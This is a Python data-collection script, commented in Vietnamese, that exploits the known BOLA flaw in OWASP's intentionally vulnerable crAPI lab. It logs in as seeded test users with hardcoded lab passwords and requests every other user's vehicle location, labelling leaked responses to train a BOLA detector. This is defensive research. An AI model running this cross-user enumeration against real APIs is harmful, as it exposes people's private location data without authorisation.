"""Thu DỮ LIỆU THẬT từ crAPI (OWASP), cổng mặc định 8888.

Dùng USER SEED sẵn (đã có xe) nên KHÔNG cần luồng onboarding/OTP.
BOLA kinh điển của crAPI: GET /identity/api/v2/vehicle/{vehicleId}/location
-> kẻ tấn công xem được vị trí xe của người khác.

Ghi cùng SCHEMA record như DVRA/VAmPI -> ghép cross-lab.

Nhãn:
  1 = attacker lấy được location xe của NGƯỜI KHÁC (BOLA)
  0 = chính chủ xem xe mình / vehicleId không tồn tại

Ví dụ:
  python scripts/01_collect_crapi.py --base-url http://localhost:8888
"""
from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

import requests

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))
from bola_ml.dataset import label_distribution, save_records  # noqa: E402

# user seed sẵn của crAPI (TestUsers.java): email, password, vehicleId
SEED_USERS = [
    ("adam007@example.com",  "adam007!123",  "f89b5f21-7829-45cb-a650-299a61090378"),
    ("pogba006@example.com", "pogba006!123", "cd515c12-0fc1-48ae-8b61-9230b70a845b"),
    ("robot001@example.com", "robot001!123", "4bae9968-ec7f-4de3-a3a0-ba1b2ab5e5e5"),
    ("test@example.com",     "Test!123",     "1929186d-8b67-4163-a208-de52a41f7301"),
    ("admin@example.com",    "Admin!123",    "f5c506f5-3af2-4120-926c-64ad8b10ddc2"),
]


class C:
    def __init__(self, base):
        self.base = base.rstrip("/")

    def login(self, email, pw):
        r = requests.post(self.base + "/identity/api/auth/login",
                          json={"email": email, "password": pw}, timeout=20)
        try:
            return r.json().get("token")
        except ValueError:
            return None

    def get_location(self, vehicle_id, token):
        h = {"Authorization": f"Bearer {token}", "Accept": "application/json"}
        t0 = time.perf_counter()
        r = requests.get(self.base + f"/identity/api/v2/vehicle/{vehicle_id}/location",
                         headers=h, timeout=20)
        el = (time.perf_counter() - t0) * 1000
        return r.status_code, el, r.text[:2000]


def rec(**kw):
    return {
        "lab": "crapi", "seed": kw["seed"], "endpoint_id": "vehicle_location",
        "object_id": kw["oid"], "seq_role": kw["seq"], "actor_role": kw["actor"],
        "method": "GET", "status": kw["status"], "elapsed_ms": round(kw["el"], 2),
        "resp_len": len(kw["text"] or ""), "id_in_path": True, "id_in_body": False,
        "id_owner": kw["id_owner"], "actor_has_token": True,
        "token_matches_owner": kw["tmo"],
        "resp_contains_victim_marker": bool(kw["marker"]) and kw["marker"] in (kw["text"] or ""),
        "label": int(kw["label"]),
    }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://localhost:8888")
    ap.add_argument("--seeds", type=int, nargs="+", default=[0])
    args = ap.parse_args()

    api = C(args.base_url)
    tokens = {}
    for email, pw, _ in SEED_USERS:
        tk = api.login(email, pw)
        if not tk:
            raise SystemExit(f"Đăng nhập crAPI thất bại cho {email} — lab sẵn sàng chưa?")
        tokens[email] = tk
    print("Đăng nhập", len(tokens), "user seed OK")

    all_recs = []
    for seed in args.seeds:
        recs = []
        for v_email, _, v_vid in SEED_USERS:
            # CONTROL: chính chủ xem xe mình
            s, el, txt = api.get_location(v_vid, tokens[v_email])
            recs.append(rec(seed=seed, oid=v_vid, seq="CONTROL", actor="victim",
                            status=s, el=el, text=txt, id_owner="self", tmo=True,
                            marker=v_vid, label=0))
            # PROBE: mọi user KHÁC thử xem xe của victim -> BOLA
            for a_email, _, _ in SEED_USERS:
                if a_email == v_email:
                    continue
                s, el, txt = api.get_location(v_vid, tokens[a_email])
                leaked = ("latitude" in (txt or "").lower()) or ("vehicleLocation" in (txt or ""))
                recs.append(rec(seed=seed, oid=f"{v_vid}@{a_email}", seq="PROBE", actor="attacker",
                                status=s, el=el, text=txt, id_owner="other", tmo=False,
                                marker="latitude" if leaked else "",
                                label=1 if (s == 200 and leaked) else 0))
            # NEG: vehicleId không tồn tại
            s, el, txt = api.get_location("00000000-0000-0000-0000-000000000000", tokens[v_email])
            recs.append(rec(seed=seed, oid=f"{v_vid}_missing", seq="PROBE", actor="attacker",
                            status=s, el=el, text=txt, id_owner="none", tmo=False,
                            marker="", label=0))
        out = ROOT / "data" / "raw" / f"crapi_seed{seed}.jsonl"
        save_records(recs, out)
        print(f"[seed {seed}] {len(recs)} record -> {out}")
        all_recs += recs
    print("Tổng crAPI:", label_distribution(all_recs))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
